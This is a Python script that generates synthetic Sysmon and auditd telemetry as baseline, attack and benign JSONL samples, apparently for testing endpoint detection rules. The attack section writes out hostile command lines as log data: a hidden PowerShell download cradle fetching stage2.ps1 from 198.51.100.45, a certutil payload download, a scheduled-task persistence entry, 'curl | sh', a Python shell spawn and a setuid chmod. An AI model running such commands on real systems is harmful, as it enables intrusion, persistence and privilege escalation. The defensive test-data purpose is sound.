"""Deterministic synthetic endpoint telemetry generator (seed 55)."""

from __future__ import annotations

import base64
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

random.seed(55)
OUT = Path(__file__).resolve().parents[1] / "data" / "samples"
OUT.mkdir(parents=True, exist_ok=True)


def sysmon(
    host: str,
    user: str,
    ts: datetime,
    pid: int,
    ppid: int,
    guid: str,
    pguid: str | None,
    image: str,
    cmdline: str,
    parent_image: str | None = None,
    parent_cmdline: str | None = None,
    integrity: str = "Medium",
    cwd: str = "C:\\Windows\\System32\\",
) -> str:
    return json.dumps(
        {
            "source": "sysmon_e1",
            "record": {
                "EventID": 1,
                "UtcTime": ts.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z",
                "Computer": host,
                "User": user,
                "ProcessId": pid,
                "ParentProcessId": ppid,
                "ProcessGuid": guid,
                "ParentProcessGuid": pguid,
                "Image": image,
                "CommandLine": cmdline,
                "CurrentDirectory": cwd,
                "ParentImage": parent_image,
                "ParentCommandLine": parent_cmdline,
                "IntegrityLevel": integrity,
                "Hashes": f"SHA256={'a' * 64}",
            },
        }
    )


def auditd(
    host: str,
    user: str,
    ts: datetime,
    pid: int,
    ppid: int,
    exe: str,
    cmdline: str,
    parent_exe: str | None = None,
    uid: int = 1000,
    cwd: str = "/home/ops",
) -> str:
    return json.dumps(
        {
            "source": "linux_auditd",
            "record": {
                "timestamp": ts.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z",
                "host": host,
                "user": user,
                "uid": uid,
                "pid": pid,
                "ppid": ppid,
                "exe": exe,
                "cmdline": cmdline,
                "parent_exe": parent_exe,
                "cwd": cwd,
            },
        }
    )


def baseline_lines() -> list[str]:
    start = datetime(2026, 12, 1, 9, 0, tzinfo=timezone.utc)
    lines: list[str] = []
    for day in range(7):
        d = start + timedelta(days=day)
        # Windows ws-fin-01 normal explorer -> chrome -> chrome, code -> powershell Get-Service
        for idx in range(3):
            t = d + timedelta(minutes=idx * 20)
            lines.append(
                sysmon(
                    "ws-fin-01",
                    "CORP\\alice",
                    t,
                    1000 + day * 10 + idx,
                    900,
                    f"fin-exp-{day}-{idx}",
                    "fin-root",
                    "C:\\Windows\\explorer.exe",
                    "C:\\Windows\\explorer.exe",
                )
            )
            lines.append(
                sysmon(
                    "ws-fin-01",
                    "CORP\\alice",
                    t + timedelta(seconds=2),
                    2000 + day * 10 + idx,
                    1000 + day * 10 + idx,
                    f"fin-chr-{day}-{idx}",
                    f"fin-exp-{day}-{idx}",
                    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                    '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"',
                    parent_image="C:\\Windows\\explorer.exe",
                )
            )
            lines.append(
                sysmon(
                    "ws-fin-01",
                    "CORP\\alice",
                    t + timedelta(seconds=5),
                    2100 + day * 10 + idx,
                    2000 + day * 10 + idx,
                    f"fin-chrc-{day}-{idx}",
                    f"fin-chr-{day}-{idx}",
                    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                    '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer',
                    parent_image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                )
            )
        # ws-dev-02 normal admin
        for idx in range(2):
            t = d + timedelta(hours=1, minutes=idx * 15)
            lines.append(
                sysmon(
                    "ws-dev-02",
                    "CORP\\bob",
                    t,
                    3000 + day * 10 + idx,
                    900,
                    f"dev-ps-{day}-{idx}",
                    "dev-code",
                    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "powershell.exe -NoLogo -Command Get-Service",
                    parent_image="C:\\Program Files\\Microsoft VS Code\\Code.exe",
                )
            )
        # Linux app-srv-01 normal systemd -> sshd, cron -> logrotate
        for idx in range(2):
            t = d + timedelta(hours=2, minutes=idx * 10)
            lines.append(
                auditd(
                    "app-srv-01",
                    "root",
                    t,
                    400 + day * 10 + idx,
                    1,
                    "/usr/sbin/sshd",
                    "/usr/sbin/sshd -D",
                    parent_exe="/usr/lib/systemd/systemd",
                    uid=0,
                    cwd="/",
                )
            )
            lines.append(
                auditd(
                    "app-srv-01",
                    "www-data",
                    t + timedelta(seconds=3),
                    500 + day * 10 + idx,
                    1,
                    "/usr/sbin/nginx",
                    "nginx: worker process",
                    parent_exe="/usr/lib/systemd/systemd",
                    uid=33,
                    cwd="/var/www",
                )
            )
    return lines


def attack_lines() -> list[str]:
    t0 = datetime(2026, 12, 10, 14, 0, tzinfo=timezone.utc)
    ps_script = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.45/stage2.ps1')"
    ps_b64 = base64.b64encode(ps_script.encode("utf-16-le")).decode()
    lines: list[str] = []

    # 1. Office -> Encoded PowerShell -> Recon chain (ws-fin-01)
    lines.append(
        sysmon(
            "ws-fin-01",
            "CORP\\alice",
            t0,
            4100,
            1000,
            "atk-word-1",
            None,
            "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            '"WINWORD.EXE" /n C:\\Users\\alice\\Downloads\\Q4_Invoice.docx',
            parent_image="C:\\Windows\\explorer.exe",
        )
    )
    lines.append(
        sysmon(
            "ws-fin-01",
            "CORP\\alice",
            t0 + timedelta(seconds=3),
            4820,
            4100,
            "atk-ps-1",
            "atk-word-1",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            f"powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand {ps_b64}",
            parent_image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
        )
    )
    lines.append(
        sysmon(
            "ws-fin-01",
            "CORP\\alice",
            t0 + timedelta(seconds=6),
            4910,
            4820,
            "atk-whoami-1",
            "atk-ps-1",
            "C:\\Windows\\System32\\whoami.exe",
            "whoami.exe /all",
            parent_image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        )
    )
    lines.append(
        sysmon(
            "ws-fin-01",
            "CORP\\alice",
            t0 + timedelta(seconds=8),
            4932,
            4820,
            "atk-ipconfig-1",
            "atk-ps-1",
            "C:\\Windows\\System32\\ipconfig.exe",
            "ipconfig.exe /all",
            parent_image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        )
    )

    # 2. LOLBin (certutil) + Execution from unusual temp/public directory + Persistence
    lines.append(
        sysmon(
            "ws-fin-01",
            "CORP\\alice",
            t0 + timedelta(minutes=20),
            5100,
            1000,
            "atk-cmd-2",
            None,
            "C:\\Windows\\System32\\cmd.exe",
            "cmd.exe /c certutil.exe",
            parent_image="C:\\Windows\\explorer.exe",
        )
    )
    lines.append(
        sysmon(
            "ws-fin-01",
            "CORP\\alice",
            t0 + timedelta(minutes=20, seconds=2),
            5120,
            5100,
            "atk-cert-2",
            "atk-cmd-2",
            "C:\\Windows\\System32\\certutil.exe",
            "certutil.exe -urlcache -split -f http://198.51.100.45/helper.bin C:\\Users\\Public\\helper.exe",
            parent_image="C:\\Windows\\System32\\cmd.exe",
        )
    )
    lines.append(
        sysmon(
            "ws-fin-01",
            "CORP\\alice",
            t0 + timedelta(minutes=20, seconds=5),
            5200,
            5100,
            "atk-pub-2",
            "atk-cmd-2",
            "C:\\Users\\Public\\helper.exe",
            "C:\\Users\\Public\\helper.exe --beacon",
            parent_image="C:\\Windows\\System32\\cmd.exe",
            cwd="C:\\Users\\Public\\",
        )
    )
    lines.append(
        sysmon(
            "ws-fin-01",
            "CORP\\alice",
            t0 + timedelta(minutes=20, seconds=9),
            5300,
            5100,
            "atk-sch-2",
            "atk-cmd-2",
            "C:\\Windows\\System32\\schtasks.exe",
            'schtasks.exe /create /tn "HealthSync" /tr "C:\\Users\\Public\\helper.exe" /sc onlogon',
            parent_image="C:\\Windows\\System32\\cmd.exe",
        )
    )

    # 3. Masquerading + Elevated execution from Temp (ws-dev-02)
    lines.append(
        sysmon(
            "ws-dev-02",
            "CORP\\bob",
            t0 + timedelta(minutes=25),
            6100,
            1000,
            "atk-masq-3",
            None,
            "C:\\Users\\bob\\AppData\\Local\\Temp\\svchost.exe",
            "C:\\Users\\bob\\AppData\\Local\\Temp\\svchost.exe -k netsvcs",
            parent_image="C:\\Windows\\System32\\cmd.exe",
            integrity="High",
            cwd="C:\\Users\\bob\\AppData\\Local\\Temp\\",
        )
    )

    # 4. Linux auditd: nginx -> bash -> python3 reverse shell + root temp payload + suid chmod
    lines.append(
        auditd(
            "app-srv-01",
            "www-data",
            t0 + timedelta(minutes=30),
            2100,
            1,
            "/usr/sbin/nginx",
            "nginx: worker process",
            parent_exe="/usr/lib/systemd/systemd",
            uid=33,
            cwd="/var/www",
        )
    )
    lines.append(
        auditd(
            "app-srv-01",
            "www-data",
            t0 + timedelta(minutes=30, seconds=2),
            2200,
            2100,
            "/bin/bash",
            '/bin/bash -c "curl -s http://198.51.100.45/p.sh | sh"',
            parent_exe="/usr/sbin/nginx",
            uid=33,
            cwd="/var/www",
        )
    )
    lines.append(
        auditd(
            "app-srv-01",
            "www-data",
            t0 + timedelta(minutes=30, seconds=4),
            2250,
            2200,
            "/usr/bin/python3",
            "python3 -c \"import socket,pty; pty.spawn('/bin/sh')\"",
            parent_exe="/bin/bash",
            uid=33,
            cwd="/tmp",
        )
    )
    lines.append(
        auditd(
            "app-srv-01",
            "root",
            t0 + timedelta(minutes=30, seconds=8),
            2310,
            2250,
            "/tmp/priv_helper",
            "/tmp/priv_helper --escalate",
            parent_exe="/usr/bin/python3",
            uid=0,
            cwd="/tmp",
        )
    )
    lines.append(
        auditd(
            "app-srv-01",
            "root",
            t0 + timedelta(minutes=30, seconds=11),
            2340,
            2250,
            "/bin/chmod",
            "chmod u+s /tmp/.x",
            parent_exe="/usr/bin/python3",
            uid=0,
            cwd="/tmp",
        )
    )
    return lines


def benign_lines() -> list[str]:
    t0 = datetime(2026, 12, 10, 16, 0, tzinfo=timezone.utc)
    lines: list[str] = []

    # 1. Normal browser launching normal child processes
    lines.append(
        sysmon(
            "ws-fin-01",
            "CORP\\alice",
            t0,
            7100,
            1000,
            "ben-chr-1",
            None,
            "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
            '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"',
            parent_image="C:\\Windows\\explorer.exe",
        )
    )
    lines.append(
        sysmon(
            "ws-fin-01",
            "CORP\\alice",
            t0 + timedelta(seconds=1),
            7105,
            7100,
            "ben-chr-2",
            "ben-chr-1",
            "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
            '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=gpu-process',
            parent_image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        )
    )

    # 2. Benign administrative PowerShell & trusted service host
    lines.append(
        sysmon(
            "ws-dev-02",
            "CORP\\bob",
            t0 + timedelta(minutes=5),
            7200,
            900,
            "ben-ps-1",
            None,
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "powershell.exe -NoLogo -Command Get-Service",
            parent_image="C:\\Program Files\\Microsoft VS Code\\Code.exe",
        )
    )
    lines.append(
        sysmon(
            "ws-dev-02",
            "NT AUTHORITY\\SYSTEM",
            t0 + timedelta(minutes=6),
            7250,
            500,
            "ben-svc-1",
            None,
            "C:\\Windows\\System32\\svchost.exe",
            "C:\\Windows\\System32\\svchost.exe -k netsvcs",
            parent_image="C:\\Windows\\System32\\services.exe",
            integrity="System",
        )
    )

    # 3. Benign Linux admin maintenance & monitoring user
    lines.append(
        auditd(
            "app-srv-01",
            "root",
            t0 + timedelta(minutes=10),
            8100,
            1,
            "/usr/sbin/logrotate",
            "logrotate /etc/logrotate.conf",
            parent_exe="/usr/lib/systemd/systemd",
            uid=0,
            cwd="/",
        )
    )
    lines.append(
        auditd(
            "app-srv-01",
            "svc_monitoring",
            t0 + timedelta(minutes=11),
            8150,
            1,
            "/usr/bin/python3",
            "python3 /opt/monitoring/check_disk.py",
            parent_exe="/usr/lib/systemd/systemd",
            uid=998,
            cwd="/opt/monitoring",
        )
    )
    return lines


if __name__ == "__main__":
    for name, fn in (
        ("baseline.jsonl", baseline_lines),
        ("attack.jsonl", attack_lines),
        ("benign.jsonl", benign_lines),
    ):
        rows = fn()
        (OUT / name).write_text("\n".join(rows) + "\n", encoding="utf-8")
        print(f"{name}: {len(rows)} events")
